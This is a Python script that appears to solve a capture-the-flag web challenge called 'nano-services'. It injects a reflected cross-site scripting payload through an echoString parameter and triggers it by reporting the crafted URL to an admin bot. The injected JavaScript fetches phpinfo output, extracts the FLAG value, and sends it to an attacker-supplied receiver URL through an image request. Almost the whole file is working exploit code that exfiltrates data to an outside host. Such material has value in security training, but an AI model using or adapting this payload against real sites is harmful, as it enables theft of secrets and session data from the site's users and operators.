#!/usr/bin/env python3
# usage: nano-services.py WEB_URL BOT_URL RECEIVER_URL   (admin bot involved)
# WEB_URL: only printed (bot uses its internal APP_URL=http://web/)
import sys, json, urllib.request, urllib.parse
web, bot, recv = sys.argv[1:4]
sep = '&' if '?' in recv else '?'
js = ("fetch('/?func=phpinfo').then(r=>r.text()).then(t=>{"
      "var m=t.match(/FLAG=[^<\\s]*/);"
      "new Image().src=" + json.dumps(recv + sep + "f=") + "+encodeURIComponent(m?m[0]:t.slice(0,300))})")
html = "<script>" + js + "</script>"
path = "?func=echoString&string=" + urllib.parse.quote(html, safe="")
print("path:", path, file=sys.stderr)
req = urllib.request.Request(bot.rstrip('/') + "/api/report",
    data=json.dumps({"path": path}).encode(), headers={"Content-Type": "application/json"})
print(urllib.request.urlopen(req, timeout=60).read().decode(), file=sys.stderr)
print("check receiver for ?f=FLAG=Alpaca{...}", file=sys.stderr)
